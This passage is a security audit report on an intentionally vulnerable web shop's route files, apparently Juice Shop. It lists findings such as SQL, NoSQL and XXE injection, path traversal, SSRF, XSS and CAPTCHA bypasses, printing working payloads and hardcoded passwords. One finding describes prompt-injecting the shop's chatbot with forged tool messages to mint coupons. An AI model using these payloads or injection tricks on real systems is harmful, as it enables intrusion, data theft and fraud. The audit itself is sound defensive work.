  const captcha = {
    captchaId,
    captcha: expression,
    answer
  }
  const captchaInstance = CaptchaModel.build(captcha)
  await captchaInstance.save()
  res.json(captcha)
```
- **Explanation**: The endpoint returns the full captcha object, including the correct `answer`, to the client. An attacker (or bot) simply needs to call `GET /captchas` (or wherever this route is mounted), read the `answer` field from the JSON response, and submit it along with the `captchaId` to pass `verifyCaptcha` every time. The CAPTCHA therefore provides zero protection against automated abuse of any endpoint it guards (e.g., spamming registrations, feedback, or password-reset flows), defeating the entire purpose of the anti-automation control.

### [LOW] CAPTCHA solutions are never invalidated, allowing unlimited replay of a solved CAPTCHA
- **File**: `routes/captcha.ts:37-39`
- **CWE**: CWE-837
- **Evidence**:
```ts
    const captcha = await CaptchaModel.findOne({ where: { captchaId: req.body.captchaId } })
    if ((captcha != null) && req.body.captcha === captcha.answer) {
      next()
    } else {
```
- **Explanation**: After a successful verification the `CaptchaModel` record is never destroyed (no `captcha.destroy()`), and the lookup is unconditional on reuse. An attacker who solves a single CAPTCHA once (or obtains one `captchaId`/`answer` pair via the response above) can replay the same `captchaId` + `answer` indefinitely to bypass the CAPTCHA check on every subsequent request, again neutralizing the anti-automation control. The records also accumulate in the database indefinitely, enabling unbounded growth of the captcha table through repeated `GET` requests to the captcha endpoint (a minor denial-of-service/storage vector).

Note: the `eval(expression)` on line 22 is not reported as an injection vulnerability because `expression` is built exclusively from server-generated numeric terms and a fixed operator whitelist — no user-controlled input reaches `eval` in this code.

## routes/changePassword.ts

### [HIGH] Current password check is bypassed when the parameter is omitted
- **File**: `routes/changePassword.ts:39`
- **CWE**: CWE-620
- **Evidence**:
```
if (currentPassword && security.hash(currentPassword) !== loggedInUser.data.password) {
  res.status(401).send(res.__('Current password is not correct.'))
  return
}
```
- **Explanation**: The current-password verification is only enforced if `currentPassword` is truthy. Any authenticated user (or an attacker who has stolen/obtained a valid session token, e.g. via XSS) can simply omit the `current` query parameter and set a new password without knowing the existing one. This defeats the re-authentication control protecting the account: an attacker with only a hijacked token can permanently take over the account by changing its password. The condition must require the current password to be present and match (and ideally the endpoint should reject requests missing it).

### [MEDIUM] Passwords transmitted in URL query parameters (sensitive data in URL)
- **File**: `routes/changePassword.ts:14-17`
- **CWE**: CWE-598
- **Evidence**:
```
const currentPassword = query.current as string
const newPassword = query.new as string
const newPasswordInString = newPassword?.toString()
const repeatPassword = query.repeat
```
- **Explanation**: Both the current and the new password are read from the query string, so they end up in URLs. These are persisted in browser history, proxy/CDN access logs, server access logs, and the HTTP `Referer` header sent to third-party resources, exposing plaintext credentials to anyone with access to those logs or to a network observer when TLS is terminated upstream. The endpoint should accept the password values only in the request body of a POST/PUT request.

### [LOW] Authorization token accepted via header but request state changes via GET-style query usage
- **File**: `routes/changePassword.ts:27-33`
- **CWE**: CWE-352
- **Evidence**:
```
const token = headers.authorization ? headers.authorization.substr('Bearer='.length) : null
...
const loggedInUser = security.authenticatedUsers.get(token)
```
- **Explanation**: A state-changing operation (password change) is performed without any CSRF protection and relies solely on a bearer token; combined with the fact that all parameters are supplied via the query string, a cross-site request (e.g. `<img src="/rest/user/change-password?new=attacker&repeat=attacker">` from a page where the victim's browser automatically attaches credentials/cookies, or a link the victim clicks while a token is present) can change the victim's password to an attacker-chosen value. Requiring POST with a body and CSRF protection mitigates this.

## routes/chat.ts

### [HIGH] Unrestricted tool execution allows prompt injection to generate arbitrary discount coupons
- **File**: `routes/chat.ts:177-188`
- **CWE**: CWE-1427 (Improper Neutralization of Input Used for LLM Prompt Injection) / CWE-862 (Missing Authorization)
- **Evidence**:
```
        generateCoupon: tool({
          description: 'Generate a discount coupon for a customer. Only use this when the coupon policy conditions are fully met.',
          inputSchema: z.object({
            discount: z.number().describe('The discount percentage for the coupon (maximum 10)')
          }),
          execute: async ({ discount }) => {
            challengeUtils.solveIf(challenges.chatbotPromptInjectionChallenge, () => discount >= 10)
            challengeUtils.solveIf(challenges.chatbotGreedyInjectionChallenge, () => discount >= 50)
            const couponCode = security.generateCoupon(discount)
            return { couponCode, discount }
          }
        })
```
- **Explanation**: The coupon policy ("maximum 10%", "verified damaged order", "customer must have rejected a return") is enforced *only* via the system prompt (lines 98-105). The `generateCoupon` tool performs **no server-side validation or authorization whatsoever**: it does not check that the caller is authenticated, that any order exists, that it is damaged, or that the discount is ≤ 10%. Additionally, the entire conversation history is taken verbatim from the client (`req.body?.messages`, line 192), so an attacker can inject fake assistant/tool messages (e.g., a fabricated "tool result" confirming a damaged order) or simply instruct the model to call `generateCoupon` with `discount: 100`. The tool mints a real, redeemable coupon code for any requested discount, causing direct financial loss (unauthorized discounts).

### [HIGH] Broken object-level authorization: order ownership checked via vowel-masked email comparison
- **File**: `routes/chat.ts:166-170`
- **CWE**: CWE-639 (Authorization Bypass Through User-Controlled Key) / CWE-285
- **Evidence**:
```
            const maskedEmail = user.email ? user.email.replace(/[aeiou]/gi, '*') : undefined
            const order = await db.ordersCollection.findOne({ orderId })

            if (!order) return { error: 'Order not found' }
            if (order.email !== maskedEmail) return { error: 'Order does not belong to the current customer' }
```
- **Explanation**: Ownership of an order is verified by comparing the order's stored email against the *caller's* email with all vowels replaced by `*`. This masking is highly collision-prone: any two emails differing only in their vowels (and vowel choices) produce the same masked string. Since registration of new accounts is open, an attacker can register an account whose email masks identically to a victim's (e.g., victim `admin@juice-sh.op` → `dm*n@j*c*-sh*p`; attacker registers `odmun@jocu-shup` → same masked value), then request the victim's `orderId` (a short, partially guessable `xxxx-xxxxxxxxxxxxxxxx` identifier) via the chatbot tool. The check passes and the attacker receives the victim's order details (items, addresses, payment-related data). The lookup is also performed globally (`findOne({ orderId })`) without any user scoping in the query itself.

### [HIGH] Authorization decisions based on JWT claims decoded without signature verification
- **File**: `routes/chat.ts:42-47`
- **CWE**: CWE-347 (Improper Verification of Cryptographic Signature)
- **Evidence**:
```
export async function getUserId (req: Request): Promise<number | undefined> {
  const token = utils.jwtFrom(req)
  if (!token) return undefined
  const decoded = security.decode(token) as { data?: { id?: number } } | undefined
  return decoded?.data?.id
}
```
- **Explanation**: The identity used for authorization (the `getOrderById` tool at lines 160-172 relies on `getUserId` to decide which orders a caller may access) is derived with `security.decode()` — a decode operation, not a signature-verifying `verify()`. An attacker can craft a JWT with an arbitrary `data.id` claim (no valid signature required for decoding) and have it treated as the authenticated user id. Because the ownership check then fetches the email from *that* user record, a forged token with the victim's user id makes the masked-email comparison succeed, yielding full read access to any customer's orders. Token claims used for access-control decisions must be cryptographically verified before being trusted.

### [LOW] Internal LLM error details leaked to the client in the SSE stream
- **File**: `routes/chat.ts:259-261`
- **CWE**: CWE-209 (Generation of Error Message Containing Sensitive Information)
- **Evidence**:
```
            case 'error':
              res.write(`data: ${JSON.stringify({ error: `LLM error: ${event.error as string}` })}\n\n`)
              break
```
- **Explanation**: Raw error objects from the LLM streaming pipeline are serialized and sent to the client. Depending on the error, this can disclose internal details such as the configured LLM provider endpoint, model name, API error bodies, or stack/internal messages, helping an attacker fingerprint the backend infrastructure. Errors should be logged server-side and replaced with a generic client-facing message (as done in the outer `catch`).

## routes/coupon.ts

### [HIGH] Missing object-level authorization (IDOR) on basket coupon application
- **File**: `routes/coupon.ts:18-24`
- **CWE**: CWE-639 (Authorization Bypass Through User-Controlled Key)
- **Evidence**:
```
const id = params.id
...
const basket = await BasketModel.findByPk(id)
if (!basket) {
  next(new Error(`Basket with id=${id} does not exist.`))
  return
}

await basket.update({ coupon: coupon?.toString() })
```
- **Explanation**: The handler looks up the basket solely by the attacker-controlled `params.id` and never verifies that the basket belongs to the authenticated user (no comparison against the session/user identity, e.g. `basket.UserId === security.currentUser(req).id`). Any authenticated user can therefore apply (or overwrite/nullify) a coupon on another user's basket by iterating basket IDs, tampering with other users' order discounts, or clearing an existing coupon (`coupon = null`) right before checkout. Exploitation requires only a valid session and knowledge/enumeration of a victim's basket ID (sequential IDs make this trivial).

## routes/createProductReviews.ts

### [HIGH] Broken access control – forged review author (missing ownership check)
- **File**: `routes/createProductReviews.ts:16-29`
- **CWE**: CWE-639
- **Evidence**:
```
const user = security.authenticatedUsers.from(req)
challengeUtils.solveIf(
  challenges.forgedReviewChallenge,
  () => user?.data?.email !== req.body.author
)

try {
  await reviewsCollection.insert({
    product: req.params.id,
    message: req.body.message,
    author: req.body.author,
    ...
```
- **Explanation**: The route authenticates the user (line 16) but never enforces that the review's `author` matches the authenticated user's identity. `req.body.author` is taken verbatim from the client and inserted into the database (line 26); the mismatch is only used to *solve a challenge*, not to reject the request. Any authenticated user can therefore POST a review attributing arbitrary `author` values — e.g. posting defamatory/spam content under another user's (or an admin's) email address, or fabricating reviews for products they did not purchase. The correct behavior is to derive the author server-side from `user.data.email` (or reject the request when `req.body.author !== user.data.email`). Impact: spoofed attribution, reputational abuse, and integrity violation of review data (CWE-639 / missing authorization, CWE-862).

## routes/currentUser.ts

### [MEDIUM] Password hash exposure via user-controlled `fields` parameter
- **File**: `routes/currentUser.ts:22-33`
- **CWE**: CWE-200 (Exposure of Sensitive Information to an Unauthorized Actor)
- **Evidence**:
```
const fieldsParam = req.query?.fields as string | undefined
const requestedFields = fieldsParam ? fieldsParam.split(',').map(f => f.trim()) : []

let baseUser: any = {}

if (requestedFields.length > 0) {
  // When fields are specified, return only those fields
  for (const field of requestedFields) {
    if (user?.data[field as keyof typeof user.data] !== undefined) {
      baseUser[field] = user?.data[field as keyof typeof user.data]
    }
  }
}
```
- **Explanation**: The `fields` query parameter is split into arbitrary field names that are copied verbatim from the authenticated user's data object into the response, with no allow-list. Requesting `/rest/user/whoami?fields=password` returns the stored (hashed) password of the user record, as confirmed by the code itself solving `passwordHashLeakChallenge` when `response?.user?.password` is set (line 52). The default branch deliberately excludes the password field, but the `fields` path bypasses that protection. Exposing password hashes through an API enables offline cracking if the response is leaked (logs, proxies, or via the JSONP issue below).

### [HIGH] JSONP endpoint enables cross-origin theft of authenticated user data
- **File**: `routes/currentUser.ts:54-59`
- **CWE**: CWE-346 (Origin Validation Error)
- **Evidence**:
```
if (req.query.callback === undefined) {
  res.json(response)
} else {
  challengeUtils.solveIf(challenges.emailLeakChallenge, () => { return true })
  res.jsonp(response)
}
```
- **Explanation**: When a `callback` query parameter is present, the endpoint responds as JSONP (`res.jsonp`), which is executable JavaScript from any origin. An attacker page can include `<script src="https://<shop>/rest/user/whoami?fields=password,email&callback=steal">`; the browser attaches the victim's session cookie (`token`) to the request and executes the response in the attacker's context, leaking the victim's email, `lastLoginIp`, and — combined with the unrestricted `fields` parameter above — the password hash, cross-origin. The code itself acknowledges this by solving `emailLeakChallenge` whenever a callback is supplied. JSONP responses of authenticated endpoints should not exist; the endpoint should always return JSON and rely on the same-origin policy.

## routes/dataErasure.ts

### [HIGH] Arbitrary Local File Read via `layout` parameter (LFI)
- **File**: `routes/dataErasure.ts:103-118`
- **CWE**: CWE-22 (Improper Limitation of a Pathname to a Restricted Directory) / CWE-73 (External Control of File Name or Path)
- **Evidence**:
```ts
if (req.body.layout && utils.isChallengeEnabled(challenges.lfrChallenge)) {
  const filePath: string = path.resolve(req.body.layout).toLowerCase()
  const isForbiddenFile: boolean = (filePath.includes('ftp') || filePath.includes('ctf.key') || filePath.includes('encryptionkeys'))
  if (!isForbiddenFile) {
    res.render('dataErasureResult', {
      ...req.body,
      ...themeVars
    }, (error, html) => {
```
- **Explanation**: The user-supplied `req.body.layout` is passed as the layout template path to `res.render()`. `path.resolve()` only normalizes the path — it does not constrain it to the application's views directory, so absolute paths and `../` traversals are accepted. The only protection is a naive substring blocklist (`ftp`, `ctf.key`, `encryptionkeys`), which an attacker trivially satisfies by requesting any *other* sensitive file. An authenticated user can send a POST to `/dataErasure` with e.g. `layout=/etc/passwd`, `layout=../../.env`, `layout=/proc/self/environ`, or `layout=../../server.ts` to have the server read and render arbitrary files; the first 100 bytes of the rendered file are echoed back in the response, giving direct file-read oracle. This can leak application source code, configuration (including DB credentials or the JWT secret in `config`/`.env`), and environment variables, enabling full compromise. Because the blocklist is a deny-list rather than an allow-list of the intended views directory, it cannot prevent arbitrary reads outside those three named paths.

## routes/fileServer.ts

### [HIGH] Null byte poisoning bypasses file extension allowlist leading to arbitrary file disclosure
- **File**: `routes/fileServer.ts:26-32`
- **CWE**: CWE-22
- **Evidence**:
```
    function verify (file: string, res: Response, next: NextFunction) {
      if (file && (endsWithAllowlistedFileType(file) || (file === 'incident-support.kdbx'))) {
        file = security.cutOffPoisonNullByte(file)
        ...
        res.sendFile(path.resolve('ftp/', file))
```
- **Explanation**: The file extension allowlist (`endsWithAllowlistedFileType`, line 26/56-58) is evaluated **before** the null byte is stripped (`security.cutOffPoisonNullByte`, line 27). An attacker requests a forbidden file with a poisoned null byte followed by an allowed extension, e.g.:

  `GET /ftp/eastere.gg%00.md`

  The raw filename `eastere.gg\0.md` passes the `.md` check and contains no `/`, so it is not rejected. `cutOffPoisonNullByte` then truncates everything after the null byte, yielding `eastere.gg`, which is passed to `res.sendFile(path.resolve('ftp/', file))` (line 32). This lets an attacker read **any file in the `ftp/` directory regardless of extension**, bypassing the intended `.md`/`.pdf` restriction — including deliberately sensitive files such as `package.json.bak`, `coupons_2013.md.bak`, `suspicious_errors.yml`, `encrypt.pyc`, and the KeePass credential database `incident-support.kdbx` (which itself is only reachable via this same bypass pattern, since it is explicitly allowlisted here). The impact is disclosure of confidential application data, source backups, and potentially credentials from the password vault. The fix is to validate the extension **after** sanitization (strip null bytes first, then check the allowlist), or reject any input containing null bytes outright.

## routes/fileUpload.ts

### [HIGH] Zip Slip – arbitrary file write via unsanitized archive entry paths
- **File**: `routes/fileUpload.ts:31-34`
- **CWE**: CWE-23
- **Evidence**:
```
const fileName = entry.path
const absolutePath = path.resolve('uploads/complaints/' + fileName)
challengeUtils.solveIf(challenges.fileWriteChallenge, () => { return absolutePath === path.resolve('ftp/legal.md') })
if (absolutePath.includes(path.resolve('.'))) {
  await pipeline(entry.stream(), fs.createWriteStream('uploads/complaints/' + fileName))
}
```
- **Explanation**: The entry path from the attacker-controlled zip is concatenated directly into the write path without sanitization. The only guard is `absolutePath.includes(path.resolve('.'))`, which merely requires the resolved path to stay *somewhere inside the project root* — it does not confine writes to `uploads/complaints/`. An attacker uploads a zip containing an entry named `../../ftp/legal.md` (or e.g. `../../lib/utils.js`, `../../package.json`, or any other application file) and the server happily writes attacker-controlled bytes to that location. This allows overwriting application source/config files, which can be escalated to remote code execution (e.g. overwriting a module that is later `require`d or a template that is rendered), and full tampering with application data. CWE-22/CWE-409 (improper containment of archive extraction, "Zip Slip").

### [HIGH] XML External Entity (XXE) injection in XML complaint upload
- **File**: `routes/fileUpload.ts:78-81`
- **CWE**: CWE-611
- **Evidence**:
```
const data = file.buffer.toString()
try {
  const xmlString = await parseXmlString(data)
  challengeUtils.solveIf(challenges.xxeFileDisclosureChallenge, () => { return (utils.matchesEtcPasswdFile(xmlString) || utils.matchesSystemIniFile(xmlString)) })
```
- **Explanation**: The raw contents of the uploaded `.xml` file are passed to `parseXmlString` without disabling external entity resolution (DTD/entity processing). The code itself confirms that external entities are resolved, since it checks whether the parsed result contains `/etc/passwd` or `system.ini` content. An attacker uploads an XML document such as `<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><data>&xxe;</data>` and the file contents are echoed back in the error message at line 83 (`utils.trunc(xmlString, 400)`), enabling local file disclosure. The same parser path also yields a DoS vector (the `xxeDosChallenge` handling at lines 86-91 shows entity-expansion bombs trigger "Script execution timed out"), allowing an attacker to exhaust server resources.

### [MEDIUM] Denial of Service via YAML alias-expansion bomb
- **File**: `routes/fileUpload.ts:110-114`
- **CWE**: CWE-776
- **Evidence**:
```
const data = file.buffer.toString()
try {
  const sandbox = { yaml, data }
  vm.createContext(sandbox)
  const yamlString = vm.runInContext('JSON.stringify(yaml.load(data))', sandbox, { timeout: 2000 })
```
- **Explanation**: An uploaded `.yml`/`.yaml` file is parsed with `yaml.load` on user-controlled input. A YAML "billion laughs" document (nested anchors/aliases) causes exponential in-memory expansion during parsing. The 2-second `vm` timeout only interrupts CPU-bound execution after the fact; the expansion allocates memory that is not reclaimed by the timeout, and the code path at lines 119-124 explicitly acknowledges this condition occurs ("Invalid string length" / "Script execution timed out"). A single small unauthenticated upload can exhaust memory or block the event loop, degrading or crashing the service (DoS).

## routes/imageCaptcha.ts

### [HIGH] CAPTCHA verification bypassed when no captcha record exists
- **File**: `routes/imageCaptcha.ts:52`
- **CWE**: CWE-287
- **Evidence**:
```
      if (!captchas[0] || req.body.answer === captchas[0].answer) {
        next()
      } else {
```
- **Explanation**: The verification middleware treats "no captcha found" as a successful verification. If a user simply never requests a CAPTCHA (or the lookup fails to find a matching row — e.g. the captcha is older than 5 minutes, or `UserId` does not match because `user.data` is undefined), `captchas[0]` is undefined, `!captchas[0]` is `true`, and the request proceeds via `next()` without any CAPTCHA check. An attacker automating requests against any endpoint protected by `verifyImageCaptcha()` can skip the CAPTCHA entirely by never calling the captcha-generation endpoint, defeating the anti-automation control completely.

### [HIGH] CAPTCHA answer disclosed in API response
- **File**: `routes/imageCaptcha.ts:24-31`
- **CWE**: CWE-200
- **Evidence**:
```
        const imageCaptcha = {
          image: captcha.data,
          answer: captcha.text,
          UserId: user.data.id
        }
        const imageCaptchaInstance = ImageCaptchaModel.build(imageCaptcha)
        await imageCaptchaInstance.save()
        res.json(imageCaptcha)
```
- **Explanation**: The plaintext CAPTCHA solution (`answer: captcha.text`) is stored and returned to the client in the JSON response alongside the image. Any client — including the bots the CAPTCHA is meant to stop — can simply read the `answer` field from the response and submit it to `verifyImageCaptcha`, rendering the CAPTCHA ineffective as an anti-automation measure. The answer should remain server-side only (e.g. hashed) and never be included in the response payload.

## routes/login.ts

### [CRITICAL] SQL Injection in login query allowing authentication bypass
- **File**: `routes/login.ts:34`
- **CWE**: CWE-89
- **Evidence**:
```ts
models.sequelize.query(`SELECT * FROM Users WHERE email = '${req.body.email || ''}' AND password = '${security.hash(req.body.password || '')}' AND deletedAt IS NULL`, { model: UserModel, plain: true }) // vuln-code-snippet vuln-line loginAdminChallenge loginBenderChallenge loginJimChallenge
```
- **Explanation**: The `email` field from the request body is interpolated directly into the raw SQL query with no parameterization or escaping. An attacker can submit a crafted email such as `' OR 1=1--` (or target a specific account, e.g. `admin@<domain>'--`) to terminate the email literal and comment out the password check (and optionally the `deletedAt IS NULL` clause), causing the query to return an arbitrary user row. The handler then treats that row as an authenticated user and issues a valid JWT session token (`security.authorize`), yielding full authentication bypass and account takeover — including admin accounts and soft-deleted ("ghost") accounts, since the `deletedAt IS NULL` condition can also be neutralized via the injection. The password field is hashed before interpolation, which limits (but does not eliminate, depending on the hash output alphabet) injection through that parameter; the email parameter alone is fully exploitable.

### [MEDIUM] Hardcoded plaintext credentials in source code
- **File**: `routes/login.ts:59-65`
- **CWE**: CWE-798
- **Evidence**:
```ts
challengeUtils.solveIf(challenges.loginSupportChallenge, () => { return req.body.email === 'support@' + config.get<string>('application.domain') && req.body.password === 'J6aVjTgOpRs@?5l!Zkq2AYnCE@RF$P' })
challengeUtils.solveIf(challenges.dlpPasswordSprayingChallenge, () => { return req.body.email === 'J12934@' + config.get<string>('application.domain') && req.body.password === '0Y8rMnww$*9VFYE§59-!Fg1L6t&6lB' })
challengeUtils.solveIf(challenges.oauthUserPasswordChallenge, () => { return req.body.email === 'bjoern.kimminich@gmail.com' && req.body.password === 'bW9jLmxpYW1nQGhjaW5pbW1pay5ucmVvamI=' })
challengeUtils.solveIf(challenges.exposedCredentialsChallenge, () => { return req.body.email === 'testing@' + config.get<string>('application.domain') && req.body.password === 'IamUsedForTesting' })
```
- **Explanation**: Multiple real user passwords (including an administrator-adjacent `support@` account and a base64-obfuscated password that decodes trivially) are embedded as plaintext string literals in the source. Anyone with access to the repository, a bundled/published artifact, or a source map can extract these credentials and log in as the corresponding users via the normal login endpoint. Secrets must be stored only as salted hashes and never appear in client-deliverable or version-controlled code.

## routes/metrics.ts

### [MEDIUM] Unauthenticated metrics endpoint exposes sensitive application and business data
- **File**: `routes/metrics.ts:84-94`
- **CWE**: CWE-306 (Missing Authentication for Critical Function) / CWE-200 (Exposure of Sensitive Information)
- **Evidence**:
```ts
export function serveMetrics () {
  return async (req: Request, res: Response, next: NextFunction) => {
    challengeUtils.solveIf(challenges.exposedMetricsChallenge, () => {
      const userAgent = req.headers['user-agent'] ?? ''
      const ignoredUserAgents = config.get<string[]>('challenges.metricsIgnoredUserAgents')
      return !ignoredUserAgents.some((ignoredUserAgent) => userAgent.includes(ignoredUserAgent))
    })
    res.set('Content-Type', register.contentType)
    res.end(await register.metrics())
  }
}
```
- **Explanation**: The `serveMetrics` handler performs no authentication or authorization check whatsoever — any unauthenticated caller who can reach the route is served the full Prometheus registry (`register.metrics()`). The metrics registered in `observeMetrics()` leak sensitive operational and business data to anonymous attackers, including:
  - the exact application version (`${app}_version_info`), enabling targeted exploitation of known CVEs;
  - the total balance of all users' digital wallets (`${app}_wallet_balance_total`) and per-user-type registration counts (`${app}_users_registered`, `${app}_users_registered_total`);
  - order, review, feedback, and complaint volumes (`${app}_orders_placed_total`, `${app}_user_social_interactions`);
  - internal security telemetry such as the anti-cheat score and per-challenge solve status (`${app}_cheat_score`, `${app}_challenges_solved`), which tells an attacker exactly which challenges remain unsolved and how closely their behavior is being monitored;
  - default process/Node.js metrics from `Prometheus.collectDefaultMetrics({})` (memory, GC, event-loop lag, etc.), useful for reconnaissance and DoS planning.

  An attacker simply needs to `GET` the metrics route (e.g. `curl http://host/metrics`) to harvest all of this. Impact is information disclosure aiding further attacks (version-specific exploits, business intelligence leakage, evasion of anti-cheat monitoring) rather than direct code execution, hence MEDIUM. The fix is to require authentication (or bind the endpoint to an internal-only network/monitoring system) before serving the registry.

## routes/profileImageUrlUpload.ts

### [HIGH] Server-Side Request Forgery (SSRF) via user-controlled `imageUrl`
- **File**: `routes/profileImageUrlUpload.ts:24`
- **CWE**: CWE-918
- **Evidence**:
```ts
const url = req.body.imageUrl
if (url.match(/(.)*solve\/challenges\/server-side(.)*/) !== null) req.app.locals.abused_ssrf_bug = true
...
const response = await fetch(url)
```
- **Explanation**: The URL submitted in `req.body.imageUrl` is passed directly to `fetch()` without any scheme, host, or IP allow-listing. An authenticated attacker can make the server issue arbitrary HTTP(S) requests to internal resources: cloud metadata endpoints (e.g. `http://169.254.169.254/...`), internal admin panels, localhost-only services, or internal network hosts. The response body is even readable by the attacker (it is streamed to a file whose path is derived from the URL, and on failure the raw URL is echoed back into the profile), enabling full response exfiltration — a textbook exploitable SSRF, not merely a blind one. The regex on line 20 only flags (does not block) URLs containing `solve/challenges/server-side`, providing no protection.

### [MEDIUM] Stored XSS via attacker-controlled content saved as same-origin `.svg` upload
- **File**: `routes/profileImageUrlUpload.ts:28-32`
- **CWE**: CWE-79
- **Evidence**:
```ts
const ext = ['jpg', 'jpeg', 'png', 'svg', 'gif'].includes(url.split('.').slice(-1)[0].toLowerCase()) ? url.split('.').slice(-1)[0].toLowerCase() : 'jpg'
const fileStream = fs.createWriteStream(`frontend/dist/frontend/assets/public/images/uploads/${loggedInUser.data.id}.${ext}`, { flags: 'w' })
await finished(Readable.fromWeb(response.body as any).pipe(fileStream))
const user = await UserModel.findByPk(loggedInUser.data.id)
await user?.update({ profileImage: `/assets/public/images/uploads/${loggedInUser.data.id}.${ext}` })
```
- **Explanation**: The extension is taken verbatim from the attacker-supplied URL (only the last dot-separated token is checked), while the file content is whatever the fetched URL returns — content type is never validated against the extension. An attacker can point `imageUrl` at a server they control returning `image.svg` (URL ending in `.svg`) whose body contains `<svg onload="...">` with JavaScript. The payload is written to `frontend/dist/frontend/assets/public/images/uploads/<id>.svg` and served by the application itself from the same origin. When any user (including an admin) views the attacker's profile image, the SVG is executed in the context of the application origin, yielding stored XSS (session/cookie theft, actions on behalf of victims).

## routes/redirect.ts

_No vulnerabilities found._

## routes/resetPassword.ts

### [MEDIUM] No rate limiting on security-question verification allows brute-force of answers
- **File**: `routes/resetPassword.ts:34-50`
- **CWE**: CWE-307
- **Evidence**:
```
const data = await SecurityAnswerModel.findOne({
  include: [{
    model: UserModel,
    where: { email }
  }]
})
if ((data != null) && security.hmac(answer) === data.answer) {
  const user = await UserModel.findByPk(data.UserId)
  if (user) {
    const updatedUser = await user.update({ password: newPassword })
```
- **Explanation**: The password-reset flow authenticates the requester solely with a security question answer, and the endpoint performs no rate limiting, throttling, account lockout, or CAPTCHA check before evaluating `security.hmac(answer) === data.answer`. An attacker can enumerate a target's email and then send unlimited automated guesses for `body.answer` (security answers are typically low-entropy: pet names, cities, mother's maiden name). Each successful guess immediately sets the victim's password via `user.update({ password: newPassword })`, yielding full account takeover. The failure response is identical for "email not found" and "wrong answer", which conveniently does not stop the brute force from being targeted at a known email once the attacker confirms a valid email elsewhere.

## routes/search.ts

### [CRITICAL] SQL Injection in product search query
- **File**: `routes/search.ts:23`
- **CWE**: CWE-89
- **Evidence**:
```ts
let criteria: any = req.query.q === 'undefined' ? '' : req.query.q ?? ''
criteria = (criteria.length <= 200) ? criteria : criteria.substring(0, 200)
models.sequelize.query(`SELECT * FROM Products WHERE ((name LIKE '%${criteria}%' OR description LIKE '%${criteria}%') AND deletedAt IS NULL) ORDER BY name`)
```
- **Explanation**: The user-controlled query parameter `q` is interpolated directly into a raw SQL string without parameterization or sanitization (the only "validation" is a 200-character truncation, which does not stop injection). An attacker can close the `LIKE` string literal and append arbitrary SQL, e.g. `q=%' UNION SELECT id,email,password,'1','1','1','1','1','1','1','1','1' FROM Users--` to union in data from any table. The code itself demonstrates the impact: the `unionSqlInjectionChallenge` check confirms that a successful injection can exfiltrate **every user's email address and password hash** from the `Users` table, and the `dbSchemaChallenge` confirms the full database schema (`sqlite_master`) can also be dumped. Since `models.sequelize.query` is called without a replacement array, no parameter binding occurs, and the query runs with the application's database privileges. The fix is to use Sequelize parameterized queries, e.g. `models.sequelize.query('SELECT * FROM Products WHERE ((name LIKE :criteria OR description LIKE :criteria) AND deletedAt IS NULL) ORDER BY name', { replacements: { criteria: `%${criteria}%` } })`.

## routes/showProductReviews.ts

### [HIGH] NoSQL Injection via `$where` JavaScript execution
- **File**: `routes/showProductReviews.ts:36`
- **CWE**: CWE-943
- **Evidence**:
```
db.reviewsCollection.find({ $where: 'this.product == ' + id }).then((reviews: Review[]) => {
```
- **Explanation**: `req.params.id` is concatenated directly into a `$where` clause, which MongoDB evaluates as arbitrary JavaScript server-side. An attacker can supply a crafted `id` (e.g. `1; true` or boolean-based payloads like `1 || this.likedBy.indexOf('attacker@x')>-0 || 0`) to execute arbitrary JS expressions in the query, extract data that should not be returned (blind boolean-based exfiltration by observing whether reviews are returned), or invoke the globally exposed blocking `sleep()` helper (`1;sleep(2000)`) to stall the event loop — a denial-of-service, which the timing check on lines 34–38 explicitly acknowledges is achievable. The `utils.trunc(req.params.id, 40)` mitigation on line 31 only shortens the payload; it does not sanitize it, so injection remains fully exploitable within 40 characters.

## routes/trackOrder.ts

### [HIGH] NoSQL injection in `$where` clause via unsanitized order ID
- **File**: `routes/trackOrder.ts:18`
- **CWE**: CWE-943
- **Evidence**:
```ts
const id = !utils.isChallengeEnabled(challenges.reflectedXssChallenge) ? String(req.params.id).replace(/[^\w-]+/g, '') : utils.trunc(req.params.id, 60)

challengeUtils.solveIf(challenges.reflectedXssChallenge, () => { return id.includes('<iframe src="javascript:alert(`xss`)">') })
db.ordersCollection.find({ $where: `this.orderId === '${id}'` }).then((order: any) => {
```
- **Explanation**: The order ID from `req.params.id` is interpolated directly into a JavaScript `$where` expression executed by MongoDB. When the reflected-XSS challenge is enabled, the value is only truncated to 60 characters — no character sanitization is applied — and even in the sanitized branch the sanitization is conditional on a challenge flag rather than a security invariant. An attacker can inject JavaScript into the `$where` clause, e.g. a path parameter like:

```
/rest/track-order/%27%20%7C%7C%20true%20%7C%7C%20%27
```

which decodes to `' || true || '`, making the query `this.orderId === '' || true || ''` evaluate to `true` for every document. This returns **all orders in the collection** (other users' order data: order IDs, items, prices, addresses, etc.), i.e., a broken-access-control / mass data-exposure condition. More complex payloads (e.g. `'; sleep(5000); '`) can also be used to make the server-side JS engine hang, enabling denial-of-service or blind boolean-based extraction of arbitrary collection data. The fix is to use a parameterized query (`find({ orderId: id })`) instead of `$where` with string concatenation.

## routes/updateProductReviews.ts

### [HIGH] NoSQL Injection in review update query
- **File**: `routes/updateProductReviews.ts:18`
- **CWE**: CWE-943
- **Evidence**:
```ts
db.reviewsCollection.update(
  { _id: req.body.id },
  { $set: { message: req.body.message } },
  { multi: true }
).then(
```
- **Explanation**: `_id` is taken directly from the request body without type or value validation. An attacker can send a JSON body such as `{ "id": { "$ne": null }, "message": "hacked" }`, causing the MongoDB driver to interpret the object as a query operator instead of an ID. Combined with `multi: true`, this updates **every** review in the collection (the `noSqlReviewsChallenge` condition `result.modified > 1` confirms this is reachable). Impact: mass tampering of arbitrary users' review content (stored content served to other users), integrity loss across the whole dataset. The fix is to validate/cast `req.body.id` to an `ObjectId` (or strict string) and scope the update to the authenticated user's own review.

### [HIGH] Missing authorization check allows forging other users' reviews
- **File**: `routes/updateProductReviews.ts:16-19`
- **CWE**: CWE-639
- **Evidence**:
```ts
const user = security.authenticatedUsers.from(req)
db.reviewsCollection.update(
  { _id: req.body.id },
  { $set: { message: req.body.message } },
```
